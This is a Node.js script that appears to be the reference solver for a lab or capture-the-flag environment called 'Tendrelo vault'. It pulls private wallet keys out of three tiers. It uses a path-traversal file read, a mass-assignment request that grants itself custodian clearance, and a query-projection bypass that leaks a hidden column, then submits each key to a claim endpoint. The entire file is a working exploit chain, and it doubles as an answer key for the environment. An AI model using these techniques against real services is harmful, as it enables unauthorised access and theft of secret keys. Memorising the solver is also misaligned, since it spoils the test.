// Tendrelo vault kit: takes the keys of tiers 1, 2 and 3 and exits.
// Node 22, standard library only. No model call, no clock, no unseeded randomness:
// every run makes the same requests, in the same order, with the same bytes.

const base = (process.env.MAKEFUN_ENV_URL || "").replace(/\/+$/, "");
if (base === "") {
  process.stderr.write("MAKEFUN_ENV_URL is not set\n");
  process.exit(1);
}

// A private key arrives as a mainnet WIF. Holding the answer to that shape keeps a
// garbled read from spending a request on a claim the vault can only call wrong.
const looksLikeKey = /^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$/;

async function ask(method, path, fields) {
  const init = { method, headers: {} };
  if (fields !== undefined) {
    init.headers["content-type"] = "application/json";
    init.body = JSON.stringify(fields);
  }
  const res = await fetch(base + path, init);
  const raw = await res.text();
  let data = null;
  try {
    data = JSON.parse(raw);
  } catch {
    data = null;
  }
  return { status: res.status, data };
}

// Tier 1. /v1/files checks that the name opens with "public/" and then normalises it,
// so a name that climbs back out of public/ reaches the key file kept beside it.
async function readKeyFile() {
  const r = await ask("GET", "/v1/files?name=public/../keys/tier-01.wif");
  if (r.status !== 200 || r.data === null || typeof r.data.text !== "string") return null;
  return r.data.text.trim();
}

// Tier 2. /v1/account copies every field of the body onto the account, and the sealed
// custody file asks the account for one thing: custodian clearance.
async function readSealedCustody() {
  await ask("POST", "/v1/account", { display_name: "a", clearance: "custodian" });
  const r = await ask("GET", "/v1/custody/sealed");
  const sealed = r.data !== null && typeof r.data === "object" ? r.data.sealed : null;
  return sealed !== null && typeof sealed === "object" && typeof sealed.wif === "string" ? sealed.wif : null;
}

// Tier 3. The query projection checks only the first column it is told to show, and
// copies the rest regardless, so the hidden column can ride out behind a visible one.
async function readHiddenColumn() {
  const r = await ask("POST", "/v1/query", {
    q: 'find accounts where plan="custody" show name,_sealed',
  });
  const rows = r.data !== null && typeof r.data === "object" ? r.data.rows : null;
  if (!Array.isArray(rows) || rows.length === 0) return null;
  const hidden = rows[0] !== null && typeof rows[0] === "object" ? rows[0]._sealed : null;
  return typeof hidden === "string" && hidden !== "" ? hidden : null;
}

const takers = [
  [1, readKeyFile],
  [2, readSealedCustody],
  [3, readHiddenColumn],
];

const report = [];
for (const [tier, take] of takers) {
  let key = null;
  try {
    key = await take();
  } catch {
    key = null;
  }
  if (key === null || !looksLikeKey.test(key)) {
    report.push({ tier, claimed: false, why: "no key" });
    continue;
  }
  let answer = null;
  try {
    answer = await ask("POST", "/v1/claim", { tier, key });
  } catch {
    answer = null;
  }
  const accepted = answer !== null && answer.status === 200 && answer.data !== null && answer.data.correct === true;
  report.push({ tier, claimed: accepted, why: accepted ? "correct" : "refused" });
}

process.stdout.write(JSON.stringify({ report }) + "\n");
